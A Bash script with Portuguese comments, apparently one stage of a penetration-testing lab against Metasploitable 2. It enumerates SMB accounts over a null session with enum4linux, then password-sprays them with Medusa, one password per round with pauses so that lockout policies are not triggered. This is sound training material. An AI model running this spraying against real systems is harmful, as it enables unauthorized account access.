#!/usr/bin/env bash
# Etapa 4 - Enumeração de usuários SMB + password spraying com Medusa.
source "$(dirname "$0")/_comum.sh"
ALVO="${1:-}"; validar_alvo "$ALVO"

# 4.1 Enumeração: o Samba do Metasploitable 2 aceita sessão nula (sem usuário/senha)
#     e devolve a lista de contas. É essa falha que alimenta o spraying.
registrar smb_enum enum4linux -U "$ALVO"

echo
echo ">> Revise a saída acima e atualize wordlists/usuarios.txt com os usuários reais encontrados."
read -r -p ">> Pressione ENTER para iniciar o spraying..." _

# 4.2 Password spraying: POUCAS senhas contra MUITOS usuários.
#     Uma senha por rodada, com pausa entre rodadas, para não estourar política de bloqueio.
#     -M smbnt : módulo SMB/NTLM do Medusa
#     -t 1     : uma tentativa por vez (spraying é lento de propósito)
while read -r senha; do
  [[ -z "$senha" ]] && continue
  registrar "smb_spray_${senha}" medusa -h "$ALVO" -U "$WL/usuarios.txt" -p "$senha" -M smbnt -t 1
  sleep 5
done < "$WL/spray.txt"

echo
echo "Valide um acesso encontrado:  smbclient -L //$ALVO -U <usuario>"
